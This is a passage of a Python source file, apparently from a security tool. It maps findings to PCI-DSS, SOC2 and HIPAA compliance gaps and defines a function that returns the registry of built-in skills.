                mapping = compliance_map[key]
                for framework, requirements in mapping.items():
                    for req in requirements:
                        frameworks_impacted[framework].add(req)
                        gaps.append({
                            "finding_type": ftype,
                            "framework": framework,
                            "requirement": req,
                            "severity": finding.get("severity", "medium"),
                            "target": finding.get("target", target),
                        })
                break

    result.context = {
        "compliance_gaps": gaps,
        "frameworks_summary": {
            fw: list(reqs) for fw, reqs in frameworks_impacted.items() if reqs
        },
    }
    result.discoveries = [{"type": "compliance_gaps", "data": result.context}]
    result.total_duration_s = time.monotonic() - t0
    result.summary = (
        f"Mapped {len(findings)} findings to compliance: "
        f"PCI-DSS={len(frameworks_impacted['PCI-DSS'])} gaps, "
        f"SOC2={len(frameworks_impacted['SOC2'])} gaps, "
        f"HIPAA={len(frameworks_impacted['HIPAA'])} gaps"
    )
    result.status = SkillStatus.COMPLETED
    return result


# =========================================================================
# Load all built-in skills (called at import time via decorators above)
# =========================================================================

def load_all() -> SkillRegistry:
    """
    Ensure all built-in skills are loaded.

    This is a no-op because skills are registered at import time via the
    @_registry.skill() decorator.  The function exists so callers can
    explicitly trigger import and get the registry back.
    """
    return _registry
